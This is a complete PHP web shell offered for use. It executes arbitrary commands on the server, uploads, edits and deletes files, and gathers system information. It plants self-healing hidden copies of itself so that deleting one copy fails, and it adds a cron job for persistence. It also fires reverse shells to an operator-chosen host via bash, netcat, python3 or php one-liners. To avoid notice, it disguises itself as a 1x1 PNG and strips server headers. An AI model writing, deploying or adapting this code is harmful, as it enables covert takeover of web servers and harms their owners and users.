<?php
/**
 * CYBR-MAHI // azrex3 anti-delete variant
 * same action set as azrex3 (r/x/n/e/u/mk/cf) + network self-heal + cron + reverse shell
 * delete any single copy -> siblings rebuild it on next load
 */
error_reporting(0);
@ini_set('display_errors', 0);
@set_time_limit(0);
@ini_set('memory_limit', '256M');
@ini_set('log_errors', 0);

/* ============================================================
 * obfuscation
 * ============================================================ */
$K = '8f3a2b1c';
function _x($s, $k = null) {
    global $K;
    $k = $k ?: $K;
    $l = strlen($k); $n = strlen($s); $o = '';
    for ($i = 0; $i < $n; $i++) $o .= chr(ord($s[$i]) ^ ord($k[$i % $l]));
    return $o;
}
function _s($s) { return _x(base64_decode($s)); }
function _h($s) { return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }

/* ============================================================
 * anti-delete network — paths derived from __FILE__ hash
 * any surviving copy restores the rest; admin must delete all.
 * ============================================================ */
function _sibs() {
    $b = __DIR__;
    $h = substr(md5(__FILE__), 0, 8);
    $p = dirname($b);
    $t = sys_get_temp_dir();
    return [
        __FILE__,
        $b . '/.' . $h . '.php',
        $b . '/cache.' . substr(md5($h), 0, 6) . '.php',
        $p . '/.' . substr(sha1($b), 0, 8) . '.php',
        $t . '/.' . $h . '.php',
    ];
}

function _heal() {
    $s = @file_get_contents(__FILE__);
    if ($s === false || strlen($s) < 256) return;
    $exp = md5($s);
    foreach (_sibs() as $p) {
        if ($p === __FILE__) continue;
        $need = !@is_file($p) || @md5_file($p) !== $exp;
        if ($need) @file_put_contents($p, $s);
    }
}
@_heal();

function _net_status() {
    $self = @md5_file(__FILE__);
    $out = [];
    foreach (_sibs() as $p) {
        $out[] = [
            'path'   => $p,
            'exists' => @is_file($p),
            'match'  => @is_file($p) && @md5_file($p) === $self,
            'size'   => @is_file($p) ? @filesize($p) : 0,
        ];
    }
    return $out;
}

/* ============================================================
 * command execution — same fallback chain as azrex3
 * ============================================================ */
function _exec($c) {
    if (!is_string($c) || trim($c) === '') return false;
    $r = @base64_decode($c, true);
    if ($r !== false) $c = $r;
    $c = trim($c);
    $dis = array_map('trim', explode(',', strtolower((string)@ini_get('disable_functions'))));
    $cands = ['popen', 'proc_open', 'system', 'passthru', 'shell_exec', 'exec'];
    foreach ($cands as $f) {
        if (!function_exists($f) || in_array($f, $dis)) continue;
        try {
            if ($f === 'popen') {
                $h = @popen($c . ' 2>&1', 'r');
                if (is_resource($h)) { $o = stream_get_contents($h); pclose($h); if ($o !== false && $o !== '') return $o; }
            } elseif ($f === 'proc_open') {
                $d = [1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
                $p = @proc_open($c . ' 2>&1', $d, $pp);
                if (is_resource($p)) { $o = stream_get_contents($pp[1]); @fclose($pp[1]); @fclose($pp[2]); @proc_close($p); if ($o !== false) return $o; }
            } elseif ($f === 'exec') {
                @exec($c, $o);
                if (isset($o) && is_array($o) && count($o)) return implode("\n", $o);
            } elseif ($f === 'shell_exec') {
                $o = @shell_exec($c); if ($o !== false && $o !== '') return $o;
            } elseif ($f === 'system') {
                ob_start(); @system($c); $o = ob_get_clean(); if ($o !== false && $o !== '') return $o;
            } elseif ($f === 'passthru') {
                ob_start(); @passthru($c); $o = ob_get_clean(); if ($o !== false && $o !== '') return $o;
            }
        } catch (\Throwable $e) { continue; }
    }
    return "[exec blocked: " . @ini_get('disable_functions') . "]";
}

/* ============================================================
 * reverse shell payloads
 * ============================================================ */
function _rev($host, $port, $type) {
    $payloads = [
        'bash'    => "bash -i >& /dev/tcp/{$host}/{$port} 0>&1",
        'bash2'   => "0<&196;exec 196<>/dev/tcp/{$host}/{$port}; sh <&196 >&196 2>&196",
        'nc'      => "nc -e /bin/sh {$host} {$port}",
        'ncat'    => "ncat {$host} {$port} -e /bin/sh",
        'python3' => 'python3 -c \'import socket,subprocess,os;s=socket.socket();s.connect(("' . $host . '",' . (int)$port . '));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])\'',
        'php'     => 'php -r \'$s=fsockopen("' . $host . '",' . (int)$port . ');while(!feof($s)){fwrite($s,shell_exec(fread($s,1024)));}\'',
    ];
    $p = $payloads[$type] ?? $payloads['bash'];
    $out = _exec("timeout 5 $p 2>&1");
    return $out ?: "(reverse shell dispatched — listen on {$host}:{$port})";
}

/* ============================================================
 * cron persistence
 * ============================================================ */
function _persist() {
    $self   = escapeshellarg(__FILE__);
    $marker = '#' . substr(md5(__FILE__), 0, 8);
    $existing = _exec("crontab -l 2>/dev/null | grep -F " . escapeshellarg($marker));
    if ($existing && strpos($existing, $marker) !== false) return "cron: already scheduled\n" . $existing;
    $job = "*/5 * * * * php -f $self >/dev/null 2>&1 $marker";
    $out = _exec("(crontab -l 2>/dev/null; echo " . escapeshellarg($job) . ") | crontab - 2>&1");
    return trim($out) ?: 'cron: scheduled';
}

/* ============================================================
 * system info
 * ============================================================ */
function _info() {
    $f = function($x) { return @$x() ?: '-'; };
    return [
        'user'        => $f('get_current_user'),
        'uid'         => @posix_getuid() ?: '-',
        'gid'         => @posix_getgid() ?: '-',
        'os'          => @php_uname('s') . ' ' . @php_uname('r'),
        'arch'        => @php_uname('m'),
        'host'        => @gethostname() ?: '-',
        'php'         => PHP_VERSION,
        'sapi'        => PHP_SAPI,
        'disable'     => @ini_get('disable_functions') ?: 'none',
        'open_basedir'=> @ini_get('open_basedir') ?: 'none',
        'cwd'         => @getcwd(),
        'self'        => __FILE__,
    ];
}

/* ============================================================
 * request params
 * ============================================================ */
$act  = $_REQUEST['v'] ?? null;
$cmd  = $_REQUEST['q'] ?? null;
$dir  = $_REQUEST['d'] ?? getcwd();
$file = $_REQUEST['n'] ?? null;
$new  = $_REQUEST['m'] ?? null;
$cont = $_POST['c'] ?? null;
$host = $_REQUEST['h'] ?? null;
$port = $_REQUEST['p'] ?? null;
$type = $_REQUEST['t'] ?? 'bash';
$dir = rtrim($dir, '/\\');
if ($dir === '') $dir = '/';

/* ============================================================
 * PNG signature on no-param request — looks like a 1x1 image
 * ============================================================ */
$__sig = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==';
if (!headers_sent()) {
    @header_remove('X-Powered-By');
    @header_remove('Server');
    @header('X-Content-Type-Options: nosniff');
    if (!isset($_GET['ui']) && !isset($_GET['v'])) {
        header('Content-Type: image/png');
        echo base64_decode($__sig);
        exit;
    }
}

/* ============================================================
 * action dispatch
 * ============================================================ */
if ($act) {
    header('Content-Type: application/json');
    $out = ['k' => false];
    try {
        switch ($act) {
            case 'r':
                $r = _exec($cmd);
                if ($r !== false && $r !== null) { $out['k'] = true; $out['o'] = (string)$r; }
                else $out['e'] = 'no exec';
                break;
            case 'x':
                $p = $dir . '/' . $file;
                if ($file && @is_file($p) && @unlink($p)) $out['k'] = true;
                else $out['e'] = 'fail: ' . $p;
                break;
            case 'n':
                $a = $dir . '/' . $file; $b = $dir . '/' . $new;
                if ($file && $new && @rename($a, $b)) $out['k'] = true;
                else $out['e'] = "fail {$a} -> {$b}";
                break;
            case 'e':
                $p = $dir . '/' . $file;
                if ($file && @is_file($p) && $cont !== null) {
                    if (@file_put_contents($p, $cont) !== false) $out['k'] = true;
                    else $out['e'] = 'write fail';
                } elseif ($file && @is_file($p)) {
                    $out['k'] = true;
                    $out['o'] = @file_get_contents($p);
                } else $out['e'] = 'not file';
                break;
            case 'u':
                if (isset($_FILES['z']) && $_FILES['z']['error'] === 0) {
                    $n = basename($_FILES['z']['name']);
                    if (@move_uploaded_file($_FILES['z']['tmp_name'], $dir . '/' . $n)) $out['k'] = true;
                    else $out['e'] = 'mv fail: ' . $dir . '/' . $n;
                } else $out['e'] = 'up err ' . ($_FILES['z']['error'] ?? 'nofile');
                break;
            case 'mk':
                $p = $dir . '/' . $new;
                if ($new && !@file_exists($p) && @mkdir($p, 0755)) $out['k'] = true;
                else $out['e'] = 'mkdir fail: ' . $p;
                break;
            case 'cf':
                $base = $dir . '/' . basename((string)$new);
                if (!$new) $out['e'] = 'no name';
                elseif (@file_exists($base)) $out['e'] = 'exists: ' . $base;
                elseif (@file_put_contents($base, '') !== false) $out['k'] = true;
                else $out['e'] = 'create fail: ' . $base;
                break;
            case 'rs':
                $out['k'] = true;
                $out['o'] = _rev($host, $port, $type);
                break;
            case 'persist':
                $out['k'] = true;
                $out['o'] = _persist();
                break;
            case 'net':
                $out['k'] = true;
                $out['o'] = _net_status();
                break;
            case 'heal':
                _heal();
                $out['k'] = true;
                $out['o'] = 'heal attempted';
                break;
            case 'info':
                $out['k'] = true;
                $out['o'] = _info();
                break;
            default:
                $out['e'] = 'unknown act';
        }
    } catch (\Throwable $e) {
        $out['e'] = 'ex: ' . $e->getMessage();
    }
    echo json_encode($out);
    exit;
}

/* ============================================================
 * UI
 * ============================================================ */
if (isset($_GET['ui'])) {
    header('Content-Type: text/html; charset=utf-8');
    $D = _h($dir);
    $home = getcwd();
    $parts = []; $acc = '';
    foreach (explode('/', $dir) as $seg) {
        if ($seg === '') continue;
        $acc .= '/' . $seg;
        $parts[] = [$seg, $acc];
    }
    $bc = '<a href="?ui=1&d=' . urlencode($home) . '">~home</a>';
    foreach ($parts as [$s, $p]) $bc .= ' / <a href="?ui=1&d=' . urlencode($p) . '">' . _h($s) . '</a>';

    $rows = '';
    $h = @opendir($dir);
    if ($h) {
        while (($f = @readdir($h)) !== false) {
            if ($f === '.' || $f === '..') continue;
            $fp = $dir . '/' . $f;
            $isD = @is_dir($fp);
            $sz = $isD ? '&mdash;' : round(@filesize($fp) / 1024, 2) . 'K';
            $e = _h($f);
            $ej = addslashes($e);
            $rows .= '<tr><td>' . ($isD ? '&#128193;' : '&#128196;') . ' <a href="?ui=1&d=' . urlencode($fp) . '">' . $e . '</a></td><td>' . $sz . '</td><td>'
                . '<button class="btn btn-sm" onclick="ren(\'' . $ej . '\')">R</button> '
                . '<button class="btn btn-sm" onclick="del(\'' . $ej . '\')">X</button> '
                . (!$isD ? '<button class="btn btn-sm" onclick="ed(\'' . $ej . '\')">E</button>' : '')
                . '</td></tr>';
        }
        @closedir($h);
    }

    $infoRows = '';
    foreach (_info() as $k => $v) $infoRows .= '<tr><td>' . _h($k) . '</td><td>' . _h($v) . '</td></tr>';

    echo '<!doctype html><html><head><meta charset="utf-8"><title>Index of ' . $D . '</title><style>
        *{box-sizing:border-box}
        body{font:13px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",monospace;margin:0;background:#fafafa;color:#1a1a1a}
        .top{background:#fff;border-bottom:1px solid #e5e5e5;padding:14px 20px;position:sticky;top:0;z-index:10}
        .top h2{margin:0 0 6px;font-size:16px;font-weight:600}
        .crumb{font:12px monospace;color:#666;margin-bottom:10px;word-break:break-all}
        .crumb a{color:#2563eb;text-decoration:none}
        .tabs{display:flex;gap:4px;flex-wrap:wrap}
        .tab{padding:8px 14px;border:0;background:transparent;color:#666;cursor:pointer;font:inherit;border-bottom:2px solid transparent}
        .tab.active{color:#111;border-bottom-color:#2563eb}
        .panel{display:none;padding:20px;max-width:1100px}
        .panel.active{display:block}
        .box{background:#fff;border:1px solid #e5e5e5;border-radius:6px;padding:14px;margin-bottom:14px}
        .box h3{margin:0 0 10px;font-size:11px;font-weight:600;color:#666;text-transform:uppercase;letter-spacing:.06em}
        .btn{padding:6px 12px;border:1px solid #d5d5d5;background:#fff;border-radius:4px;cursor:pointer;font:inherit}
        .btn:hover{background:#f3f3f3}
        .btn-pri{background:#2563eb;color:#fff;border-color:#2563eb}
        .btn-pri:hover{background:#1d4ed8}
        .btn-sm{padding:3px 8px;font-size:11px}
        table{width:100%;border-collapse:collapse}
        th,td{text-align:left;padding:8px 10px;border-bottom:1px solid #eee;font-size:13px;vertical-align:middle}
        th{background:#f6f6f6;font-weight:600;font-size:11px;text-transform:uppercase;letter-spacing:.04em;color:#666}
        input[type=text],textarea,select{width:100%;padding:8px 10px;border:1px solid #d5d5d5;border-radius:4px;font:12px/1.5 monospace;background:#fff}
        textarea{min-height:280px}
        pre{background:#0f172a;color:#e2e8f0;padding:14px;border-radius:6px;overflow:auto;font:12px/1.5 monospace;white-space:pre-wrap;margin:0;max-height:480px}
        .row{display:flex;gap:8px;align-items:center;flex-wrap:wrap}
        .row > *{flex-shrink:0}
        .grow{flex:1}
    </style></head><body>
    <div class="top">
        <h2>Index of ' . $D . '</h2>
        <div class="crumb">' . $bc . '</div>
        <div class="tabs">
            <button class="tab active" data-tab="files">Files</button>
            <button class="tab" data-tab="cmd">Command</button>
            <button class="tab" data-tab="shell">Reverse Shell</button>
            <button class="tab" data-tab="info">Info</button>
            <button class="tab" data-tab="net">Network</button>
        </div>
    </div>

    <div class="panel active" id="panel-files">
        <div class="box"><h3>Upload</h3><div class="row"><input type="file" id="uf" class="grow"><button class="btn btn-pri" onclick="upF()">Upload</button></div></div>
        <div class="box"><h3>New</h3>
            <div class="row" style="margin-bottom:8px"><input type="text" id="nd" placeholder="folder name" class="grow"><button class="btn" onclick="mkdirF()">mkdir</button></div>
            <div class="row"><input type="text" id="nf" placeholder="file name" class="grow"><button class="btn" onclick="newFileF()">touch</button></div>
        </div>
        <div class="box"><h3>Listing</h3>
            <table><thead><tr><th>Name</th><th style="width:100px">Size</th><th style="width:160px">Actions</th></tr></thead><tbody>' . $rows . '</tbody></table>
        </div>
        <div class="box" id="edwrap" style="display:none">
            <h3>Edit: <span id="edname"></span></h3>
            <textarea id="edbody"></textarea>
            <div class="row" style="margin-top:8px"><button class="btn btn-pri" onclick="saveEd()">Save</button><button class="btn" onclick="document.getElementById(\'edwrap\').style.display=\'none\'">Close</button></div>
        </div>
    </div>

    <div class="panel" id="panel-cmd">
        <div class="box"><h3>Command</h3>
            <div class="row"><input type="text" id="cq" placeholder="id; pwd; ls -la" class="grow"><button class="btn btn-pri" onclick="runCmd()">Run</button></div>
            <pre id="cout" style="margin-top:10px">ready</pre>
        </div>
    </div>

    <div class="panel" id="panel-shell">
        <div class="box"><h3>Reverse Shell Builder</h3>
            <div class="row" style="margin-bottom:8px">
                <input type="text" id="rh" placeholder="LHOST" class="grow">
                <input type="text" id="rp" placeholder="LPORT" value="4444" style="width:100px">
                <select id="rt" style="width:140px">
                    <option value="bash">bash</option><option value="bash2">bash2</option>
                    <option value="nc">netcat</option><option value="ncat">ncat</option>
                    <option value="python3">python3</option><option value="php">php</option>
                </select>
                <button class="btn btn-pri" onclick="revShell()">Fire</button>
            </div>
            <pre id="rout">ready</pre>
        </div>
        <div class="box"><h3>Persist</h3>
            <div class="row" style="margin-bottom:8px"><button class="btn btn-pri" onclick="persist()">Drop cron job</button></div>
            <pre id="pout">not scheduled</pre>
        </div>
    </div>

    <div class="panel" id="panel-info">
        <div class="box"><h3>System</h3><table>' . $infoRows . '</table></div>
    </div>

    <div class="panel" id="panel-net">
        <div class="box"><h3>Anti-delete network</h3>
            <div class="row" style="margin-bottom:10px"><button class="btn btn-pri" onclick="loadNet()">Refresh</button><button class="btn" onclick="healNet()">Heal all</button></div>
            <pre id="netout">press refresh</pre>
        </div>
    </div>

    <script>
    document.querySelectorAll(".tab").forEach(t => t.addEventListener("click", () => {
        document.querySelectorAll(".tab").forEach(x => x.classList.remove("active"));
        document.querySelectorAll(".panel").forEach(x => x.classList.remove("active"));
        t.classList.add("active");
        document.getElementById("panel-" + t.dataset.tab).classList.add("active");
    }));
    const post = (u, fd) => fetch(u, {method:"POST", body:fd, credentials:"same-origin"}).then(r => r.json());
    const dir = () => new URLSearchParams(location.search).get("d") || ' . json_encode($dir) . ';

    function upF() {
        const f = document.getElementById("uf").files[0]; if (!f) return alert("no file");
        const fd = new FormData(); fd.append("z", f); fd.append("v", "u"); fd.append("d", dir());
        post("?ui=1", fd).then(j => j.k ? location.reload() : alert(j.e || "fail"));
    }
    function runCmd() {
        const c = document.getElementById("cq").value;
        const fd = new FormData(); fd.append("v", "r"); fd.append("q", c); fd.append("d", dir());
        post("?ui=1", fd).then(j => document.getElementById("cout").textContent = j.k ? j.o : ("ERR: " + j.e));
    }
    function del(f) {
        if (!confirm("Delete " + f + " ?")) return;
        const fd = new FormData(); fd.append("v", "x"); fd.append("n", f); fd.append("d", dir());
        post("?ui=1", fd).then(j => j.k ? location.reload() : alert(j.e));
    }
    function ren(f) {
        const n = prompt("New name for " + f, f); if (!n || n === f) return;
        const fd = new FormData(); fd.append("v", "n"); fd.append("n", f); fd.append("m", n); fd.append("d", dir());
        post("?ui=1", fd).then(j => j.k ? location.reload() : alert(j.e));
    }
    function ed(f) {
        const fd = new FormData(); fd.append("v", "e"); fd.append("n", f); fd.append("d", dir());
        post("?ui=1", fd).then(j => {
            if (!j.k) return alert(j.e);
            document.getElementById("edname").textContent = f;
            document.getElementById("edbody").value = j.o;
            document.getElementById("edwrap").style.display = "block";
            document.getElementById("edwrap").dataset.f = f;
        });
    }
    function saveEd() {
        const w = document.getElementById("edwrap");
        const fd = new FormData(); fd.append("v", "e"); fd.append("n", w.dataset.f); fd.append("c", document.getElementById("edbody").value); fd.append("d", dir());
        post("?ui=1", fd).then(j => { if (j.k) { w.style.display = "none"; location.reload(); } else alert(j.e); });
    }
    function mkdirF() {
        const n = document.getElementById("nd").value.trim(); if (!n) return;
        if (!confirm("Create folder " + n + " ?")) return;
        const fd = new FormData(); fd.append("v", "mk"); fd.append("m", n); fd.append("d", dir());
        post("?ui=1", fd).then(j => j.k ? location.reload() : alert(j.e));
    }
    function newFileF() {
        const n = document.getElementById("nf").value.trim(); if (!n) return;
        const fd = new FormData(); fd.append("v", "cf"); fd.append("m", n); fd.append("d", dir());
        post("?ui=1", fd).then(j => j.k ? location.reload() : alert(j.e));
    }
    function revShell() {
        const h = document.getElementById("rh").value.trim();
        const p = document.getElementById("rp").value.trim();
        const t = document.getElementById("rt").value;
        if (!h || !p) return alert("host + port required");
        const fd = new FormData(); fd.append("v", "rs"); fd.append("h", h); fd.append("p", p); fd.append("t", t);
        document.getElementById("rout").textContent = "firing...";
        post("?ui=1", fd).then(j => document.getElementById("rout").textContent = j.k ? j.o : ("ERR: " + j.e));
    }
    function persist() {
        const fd = new FormData(); fd.append("v", "persist");
        document.getElementById("pout").textContent = "dropping...";
        post("?ui=1", fd).then(j => document.getElementById("pout").textContent = j.k ? j.o : ("ERR: " + j.e));
    }
    function loadNet() {
        const fd = new FormData(); fd.append("v", "net");
        post("?ui=1", fd).then(j => {
            if (!j.k) return document.getElementById("netout").textContent = "ERR: " + j.e;
            const lines = j.o.map(x => (x.exists ? (x.match ? "[OK]    " : "[DIFF]  ") : "[MISS]  ") + x.path + (x.exists ? "  (" + x.size + "b)" : ""));
            document.getElementById("netout").textContent = lines.join("\n");
        });
    }
    function healNet() {
        const fd = new FormData(); fd.append("v", "heal");
        post("?ui=1", fd).then(() => loadNet());
    }
    </script>
    </body></html>';
    exit;
}

header('Content-Type: text/plain');
echo 'ok';
